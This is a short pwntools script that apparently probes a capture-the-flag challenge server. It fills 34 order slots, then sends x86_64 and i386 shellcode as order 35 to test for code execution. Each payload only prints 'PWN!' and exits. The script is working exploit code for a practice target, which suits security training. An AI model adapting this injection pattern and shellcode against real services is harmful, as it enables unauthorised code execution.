#!/usr/bin/env python3
from pwn import context, remote

context.log_level = "error"
HOST = "challenges.ringzer0ctf.com"
PORT = 10235

SC64 = (
    b"\x6a\x01\x58\x6a\x01\x5f\x68\x50\x57\x4e\x21\x48\x89\xe6"
    b"\x6a\x04\x5a\x0f\x05\x6a\x3c\x58\x31\xff\x0f\x05"
)
SC32 = (
    b"\x31\xc0\xb0\x04\x31\xdb\x43\x68\x50\x57\x4e\x21\x89\xe1\xb2\x04\xcd\x80"
    b"\x31\xc0\xb0\x01\x31\xdb\xcd\x80"
)


def update(io, idx, data):
    io.sendlineafter(b"Your option:", b"3")
    io.sendlineafter(b"Order ID:", str(idx).encode())
    io.sendafter(b"Order information:", data + b"\n")


def run(label, sc):
    io = remote(HOST, PORT, timeout=5)
    io.recvuntil(b"Your option:")
    for i in range(1, 35):
        update(io, i, b"PAD")
        io.recvuntil(b"Your option:")
    update(io, 35, sc)
    out = io.recvrepeat(3)
    print(f"===== {label} =====")
    print(out.decode("latin1", "replace"))
    io.close()


run("x86_64", SC64)
run("i386", SC32)
